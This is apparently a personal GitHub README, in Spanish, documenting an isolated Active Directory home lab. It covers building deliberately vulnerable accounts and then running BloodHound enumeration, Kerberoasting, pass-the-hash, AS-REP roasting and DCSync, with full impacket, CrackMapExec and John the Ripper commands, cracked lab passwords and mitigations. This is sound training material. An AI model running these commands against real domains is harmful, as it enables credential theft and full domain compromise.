<img src="img/cabecera.svg" width="100%" alt="AD Home Lab de Krinoxx">

# Active Directory Home Lab

Monté este laboratorio en local, con VMware, para aprender a atacar y defender Active Directory a mi ritmo. Aquí documento cada ataque de principio a fin: por qué funciona, los comandos que lancé, lo que saqué y cómo se cierra la puerta.

Todo pasa en un entorno aislado, con usuarios y contraseñas inventados para el lab. Nada de esto se toca fuera de aquí: estas técnicas solo se usan en sistemas propios o con permiso por escrito.

## Índice

1. [La red del lab](#la-red-del-lab)
2. [Usuarios](#usuarios)
3. [Montaje paso a paso](#montaje-paso-a-paso)
4. [Ataques](#ataques)
5. [Mitigaciones de un vistazo](#mitigaciones-de-un-vistazo)
6. [Referencias](#referencias)

## La red del lab

<img src="img/red.svg" width="100%" alt="Topología: DC01, PC01 y PC02 en el dominio lab.local, y Kali fuera del dominio, conectados a la red host-only VMnet2">

## Usuarios

| Usuario | Contraseña | Rol | Vulnerabilidad |
|---|---|---|---|
| Administrator | P@ssw0rd123! | Domain Admin | — |
| jsmith | Password1 | Usuario estándar | Contraseña débil |
| mjohnson | Summer2023! | Usuario estándar | Contraseña débil |
| svc-sql | MYpassword123# | Service Account | Kerberoastable (SPN registrado) |
| localadmin | P@ssw0rd123! | Domain Admin | Pass-the-Hash / DCSync |
| asrepuser | Welcome1! | Usuario estándar | AS-REP Roastable (pre-auth desactivada) |

---

## Montaje paso a paso

### Fase 1 — Domain Controller (WIN-DC01)

#### Red — IP estática

```powershell
New-NetIPAddress -InterfaceAlias "Ethernet0" -IPAddress 192.168.100.10 -PrefixLength 24 -DefaultGateway 192.168.100.1
Set-DnsClientServerAddress -InterfaceAlias "Ethernet0" -ServerAddresses 192.168.100.10
```

#### Instalar y promover AD DS

```powershell
Install-WindowsFeature -Name AD-Domain-Services -IncludeManagementTools

Install-ADDSForest `
  -DomainName "lab.local" `
  -DomainNetbiosName "LAB" `
  -ForestMode "WinThreshold" `
  -DomainMode "WinThreshold" `
  -InstallDns:$true `
  -SafeModeAdministratorPassword (ConvertTo-SecureString "P@ssw0rd123!" -AsPlainText -Force) `
  -Force:$true
```

#### Configurar DHCP

```powershell
Install-WindowsFeature -Name DHCP -IncludeManagementTools
Add-DhcpServerInDC -DnsName "WIN-DC01.lab.local" -IPAddress 192.168.100.10
Add-DhcpServerv4Scope -Name "Lab Network" -StartRange 192.168.100.100 -EndRange 192.168.100.200 -SubnetMask 255.255.255.0 -State Active
Set-DhcpServerv4OptionValue -ScopeId 192.168.100.0 -Router 192.168.100.1 -DnsServer 192.168.100.10 -DnsDomain "lab.local"
Add-DhcpServerv4ExclusionRange -ScopeId 192.168.100.0 -StartRange 192.168.100.1 -EndRange 192.168.100.99
```

#### Crear usuarios vulnerables

```powershell
New-ADOrganizationalUnit -Name "Lab Users" -Path "DC=lab,DC=local"
New-ADOrganizationalUnit -Name "Service Accounts" -Path "DC=lab,DC=local"

New-ADUser -Name "John Smith" -SamAccountName "jsmith" -UserPrincipalName "jsmith@lab.local" `
  -Path "OU=Lab Users,DC=lab,DC=local" `
  -AccountPassword (ConvertTo-SecureString "Password1" -AsPlainText -Force) `
  -Enabled $true -PasswordNeverExpires $true

New-ADUser -Name "Mary Johnson" -SamAccountName "mjohnson" -UserPrincipalName "mjohnson@lab.local" `
  -Path "OU=Lab Users,DC=lab,DC=local" `
  -AccountPassword (ConvertTo-SecureString "Summer2023!" -AsPlainText -Force) `
  -Enabled $true -PasswordNeverExpires $true

# Service account con SPN — vulnerable a Kerberoasting
New-ADUser -Name "SQL Service" -SamAccountName "svc-sql" -UserPrincipalName "svc-sql@lab.local" `
  -Path "OU=Service Accounts,DC=lab,DC=local" `
  -AccountPassword (ConvertTo-SecureString "MYpassword123#" -AsPlainText -Force) `
  -Enabled $true -PasswordNeverExpires $true
setspn -A MSSQLSvc/WIN-DC01.lab.local:1433 LAB\svc-sql
setspn -A MSSQLSvc/WIN-DC01:1433 LAB\svc-sql

# Admin de dominio — vulnerable a Pass-the-Hash y DCSync
New-ADUser -Name "Local Admin" -SamAccountName "localadmin" -UserPrincipalName "localadmin@lab.local" `
  -Path "OU=Lab Users,DC=lab,DC=local" `
  -AccountPassword (ConvertTo-SecureString "P@ssw0rd123!" -AsPlainText -Force) `
  -Enabled $true -PasswordNeverExpires $true
Add-ADGroupMember -Identity "Admins. del dominio" -Members "localadmin"

# Usuario sin pre-autenticación Kerberos — vulnerable a AS-REP Roasting
New-ADUser -Name "AS Rep User" -SamAccountName "asrepuser" -UserPrincipalName "asrepuser@lab.local" `
  -Path "OU=Lab Users,DC=lab,DC=local" `
  -AccountPassword (ConvertTo-SecureString "Welcome1!" -AsPlainText -Force) `
  -Enabled $true -PasswordNeverExpires $true
Set-ADAccountControl -Identity "asrepuser" -DoesNotRequirePreAuth $true
```

![ipconfig DC](./docs/screenshots/fase1-01-ipconfig.PNG)

*IP estática asignada al DC — 192.168.100.10*

![Dominio activo](./docs/screenshots/fase1-02-domain-activo.PNG)

*lab.local promovido correctamente*

![DCDiag OK](./docs/screenshots/fase1-03-dcdiag-ok.PNG)

*Servicios del DC sin errores*

![DHCP](./docs/screenshots/fase1-04-dhcp-scope.PNG)

*Scope DHCP activo — rango 192.168.100.100-200*

![SPN svc-sql](./docs/screenshots/fase1-05-spn-svc-sql.PNG)

*Service account con SPN registrado — objetivo Kerberoasting*

![Usuarios AD](./docs/screenshots/fase1-06-usuarios-ad.PNG)

*Usuarios del laboratorio creados y habilitados*

---

### Fase 2 — Clientes Windows 10

```powershell
# WIN-PC01
New-NetIPAddress -InterfaceAlias "Ethernet0" -IPAddress 192.168.100.21 -PrefixLength 24 -DefaultGateway 192.168.100.1
Set-DnsClientServerAddress -InterfaceAlias "Ethernet0" -ServerAddresses 192.168.100.10

# WIN-PC02
New-NetIPAddress -InterfaceAlias "Ethernet0" -IPAddress 192.168.100.22 -PrefixLength 24 -DefaultGateway 192.168.100.1
Set-DnsClientServerAddress -InterfaceAlias "Ethernet0" -ServerAddresses 192.168.100.10

# Unir al dominio (en cada cliente)
Add-Computer -DomainName "lab.local" -Credential (Get-Credential) -Restart

# Añadir localadmin como admin local
Add-LocalGroupMember -Group "Administradores" -Member "LAB\localadmin"

# Deshabilitar Firewall y Defender para el lab
Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False
Set-MpPreference -DisableRealtimeMonitoring $true
```

![Equipos en AD](./docs/screenshots/fase2-03-computers-ad.png)

*DC01, PC01 y PC02 registrados en el dominio*

---

### Fase 3 — Kali Linux

```bash
echo "nameserver 192.168.100.10" | sudo tee /etc/resolv.conf

ping -c 3 192.168.100.10
nslookup lab.local 192.168.100.10
```

![Ping al DC](./docs/screenshots/fase3-02-ping-dc.png)

*Conectividad con WIN-DC01 confirmada*

---

## Ataques

<p>
<img src="img/ataque-enum.svg" width="49%" alt="Enumeración con BloodHound">
<img src="img/ataque-kerb.svg" width="49%" alt="Kerberoasting">
<img src="img/ataque-pth.svg" width="49%" alt="Pass-the-Hash">
<img src="img/ataque-asrep.svg" width="49%" alt="AS-REP Roasting">
<img src="img/ataque-dcsync.svg" width="49%" alt="DCSync">
</p>

| Técnica | Herramienta | Estado |
|---|---|---|
| Enumeración AD | BloodHound CE + bloodhound-python | ✅ Completado |
| Kerberoasting | Impacket GetUserSPNs + John the Ripper | ✅ Completado |
| Pass-the-Hash | Impacket secretsdump + CrackMapExec | ✅ Completado |
| AS-REP Roasting | Impacket GetNPUsers + John the Ripper | ✅ Completado |
| DCSync | Impacket secretsdump | ✅ Completado |

---

## Enumeración con BloodHound

### Por qué empiezo aquí

Antes de lanzar cualquier ataque necesito saber qué hay en el dominio: qué usuarios existen, qué permisos tienen, qué máquinas están activas y qué rutas llevan a Domain Admin. Sin esta fase estoy atacando a ciegas.

BloodHound resuelve esto mapeando todas las relaciones del dominio en un grafo visual. Una vez importados los datos puedo hacer queries para identificar exactamente qué cuentas son atacables y cuál es el camino más corto hacia los privilegios máximos.

### Proceso de investigación

Lo primero que me pregunto es: **¿con qué credenciales puedo recopilar datos?** bloodhound-python necesita un usuario del dominio válido, pero no hace falta que sea administrador. Uso `jsmith` con contraseña débil — un usuario estándar que en un entorno real podría haberse obtenido mediante password spraying o phishing.

El flag `-c all` le dice al colector que recopile todo: usuarios, grupos, equipos, GPOs, sesiones activas y ACLs. Más datos significa mejor mapa de ataque.

```bash
bloodhound-python \
  -u jsmith \
  -p 'Password1' \
  -d lab.local \
  -ns 192.168.100.10 \
  -c all \
  --zip
```

Una vez importado el ZIP en BloodHound CE, ejecuto la query de cuentas Kerberoastables:

```cypher
MATCH (u:User {hasspn:true}) RETURN u
```

### Resultado

```
SVC-SQL@LAB.LOCAL  → Kerberoastable
KRBTGT@LAB.LOCAL   → Kerberoastable (no explotable en la práctica)
```

![BloodHound collect](./docs/screenshots/fase4-01-bloodhound-collect.png)

*bloodhound-python recopila 3 equipos, 8 usuarios y 52 grupos*

![BloodHound grafo](./docs/screenshots/fase4-02-bloodhound-graph.png)

*Dominio LAB.LOCAL mapeado en BloodHound CE*

![Kerberoastable accounts](./docs/screenshots/fase4-03-kerberoastable.png)

*Query Cypher identifica SVC-SQL como objetivo Kerberoastable*

### Mitigación

- Principio de mínimo privilegio — revisar ACLs del dominio regularmente
- Limitar consultas LDAP masivas desde un único origen
- Monitorizar actividad LDAP anómala (eventos 1644 en el DC)

---

## Kerberoasting

### Por qué es posible este ataque

Kerberos permite que cualquier usuario autenticado del dominio solicite un TGS para cualquier cuenta con SPN registrado. El ticket llega cifrado con el hash NTLM de esa service account y se puede crackear offline sin límite de intentos ni alertas en el DC.

### Proceso de investigación

```bash
impacket-GetUserSPNs lab.local/jsmith:'Password1' \
  -dc-ip 192.168.100.10 \
  -request \
  -outputfile kerberoast.hash

john --format=krb5tgs \
  --wordlist=/usr/share/wordlists/rockyou.txt \
  kerberoast.hash
```

### Resultado

```
svc-sql : MYpassword123#
```

![Kerberoasting hash](./docs/screenshots/fase4-04-kerberoasting-hash.png)

*TGS de svc-sql obtenido con credenciales de usuario estándar*

![Contraseña crackeada](./docs/screenshots/fase4-05-kerberoasting-cracked.png)

*John the Ripper crackea MYpassword123# en segundos*

### Mitigación

- Contraseñas de más de 25 caracteres aleatorios en todas las service accounts
- Usar **Group Managed Service Accounts (gMSA)**
- Auditar cuentas con SPN: `Get-ADUser -Filter {ServicePrincipalName -ne "$null"}`

---

## Pass-the-Hash

### Por qué es posible este ataque

Windows almacena credenciales como hashes NTLM en memoria (LSASS). NTLM acepta el hash directamente como autenticación sin necesitar la contraseña en texto claro.

### Proceso de investigación

```bash
impacket-secretsdump lab.local/localadmin:'P@ssw0rd123!'@192.168.100.10

crackmapexec smb 192.168.100.0/24 \
  -u localadmin \
  -H 7dfa0531d73101ca080c7379a9bff1c7
```

### Resultado

```
192.168.100.10  [+] lab.local\localadmin (Pwn3d!)
192.168.100.21  [+] lab.local\localadmin (Pwn3d!)
192.168.100.22  [+] lab.local\localadmin (Pwn3d!)
```

![Secretsdump hashes](./docs/screenshots/fase4-07-ntlm-hashes.png)

*Hashes NTLM de todos los usuarios del dominio extraídos*

![Pass-the-Hash Pwn3d](./docs/screenshots/fase4-08-pass-the-hash.png)

*Acceso como Domain Admin sin contraseña — Pwn3d!*

### Mitigación

- Deshabilitar NTLM donde sea posible y forzar Kerberos
- Activar **Windows Defender Credential Guard**
- Implementar **LAPS** para contraseñas de admin local únicas por máquina
- **Protected Users Security Group** para cuentas privilegiadas

---

## AS-REP Roasting

### Por qué es posible este ataque

Sin pre-autenticación Kerberos habilitada, cualquiera puede solicitar un AS-REP cifrado con la contraseña del usuario sin necesitar ninguna credencial del dominio.

### Proceso de investigación

```bash
impacket-GetNPUsers lab.local/asrepuser \
  -dc-ip 192.168.100.10 \
  -no-pass \
  -format john \
  -outputfile asrep.hash

john asrep.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

### Resultado

```
asrepuser : Welcome1!
```

![AS-REP hash obtenido](./docs/screenshots/fase5-02-asrep-hash.png)

*Hash obtenido sin ninguna credencial del dominio*

![AS-REP crackeado](./docs/screenshots/fase5-03-asrep-cracked.png)

*Welcome1! crackeado con John the Ripper*

### Mitigación

- Forzar pre-autenticación Kerberos en todos los usuarios sin excepción
- Auditar periódicamente: `Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}`

---

## DCSync

### Por qué es posible este ataque

Si una cuenta tiene permisos de replicación de directorio puede simular ser un DC y pedirle al DC real todos los hashes del dominio, incluyendo Administrator y krbtgt.

### Proceso de investigación

```bash
# DCSync completo
impacket-secretsdump lab.local/localadmin:'P@ssw0rd123!'@192.168.100.10 \
  -just-dc

# Hash de krbtgt — base para Golden Ticket
impacket-secretsdump lab.local/localadmin:'P@ssw0rd123!'@192.168.100.10 \
  -just-dc-user krbtgt
```

### Resultado

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NTLM_HASH>:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<NTLM_HASH>:::
```

![DCSync todos los hashes](./docs/screenshots/fase6-01-dcsync-all.png)

*Replicación completa del dominio — todos los hashes extraídos*

![DCSync krbtgt](./docs/screenshots/fase6-03-dcsync-krbtgt.png)

*Hash de krbtgt obtenido — base para Golden Ticket*

### Mitigación

- Auditar y restringir permisos de replicación
- Monitorizar eventos **4662** en el log de seguridad del DC
- Si se detecta DCSync: rotar el hash de `krbtgt` **dos veces** seguidas

---

## Mitigaciones de un vistazo

| Ataque | Mitigación principal |
|---|---|
| Enumeración BloodHound | Mínimo privilegio · Limitar LDAP · Evento 1644 |
| Kerberoasting | Contraseñas +25 chars · Usar gMSA |
| Pass-the-Hash | Deshabilitar NTLM · Credential Guard · LAPS |
| AS-REP Roasting | Forzar pre-autenticación en todos los usuarios |
| DCSync | Restringir replicación · Evento 4662 · Rotar krbtgt x2 |

---

## Referencias

- [HackTricks — Active Directory Methodology](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)
- [Impacket — GitHub](https://github.com/fortra/impacket)
- [BloodHound CE — GitHub](https://github.com/SpecterOps/BloodHound)
- [PayloadsAllTheThings — AD Attacks](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md)
- [TarlogicSecurity — Kerberos Cheatsheet](https://gist.github.com/TarlogicSecurity/2f221924fef8c14a1d8e29f3cb5c5c4a)
- [CrackMapExec Wiki](https://wiki.porchetta.industries)
